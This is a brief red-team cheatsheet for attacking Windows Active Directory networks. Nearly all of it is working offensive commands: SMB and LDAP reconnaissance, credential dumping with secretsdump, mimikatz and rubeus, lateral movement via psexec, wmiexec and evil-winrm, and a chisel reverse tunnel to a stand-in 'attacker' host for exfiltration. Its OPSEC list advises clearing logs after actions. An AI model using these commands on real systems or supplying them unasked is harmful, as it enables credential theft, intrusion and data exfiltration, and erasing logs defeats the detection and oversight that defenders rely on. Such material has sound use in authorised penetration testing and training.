# Red Team Cheatsheet

## Initial Access
```bash
# Phishing
# Social engineering
# Physical access
```

## Recon interno
```bash
crackmapexec smb 192.168.1.0/24 -u '' -p ''
ldapdomaindump ldap://target
bloodhound-python -d domain.local -u user -p pass -c All
```

## Credential access
```bash
impacket-secretsdump domain.local/user:pass@target
mimikatz # sekurlsa::logonpasswords
rubeus.exe dump /service:krbtgt
```

## Lateral movement
```bash
impacket-psexec domain.local/admin:pass@target
impacket-wmiexec domain.local/admin:pass@target
evil-winrm -i target -u admin -p pass
```

## Persistence
```bash
# Golden ticket
# Silver ticket
# DCShadow
# Scheduled tasks
```

## Exfiltration
```bash
chisel client http://attacker:8080 R:socks
# DNS tunneling
# HTTPS exfil
```

## OPSEC
- Always use legitimate user agents
- Time operations to blend with business hours
- Clean logs after actions
- Use encrypted channels
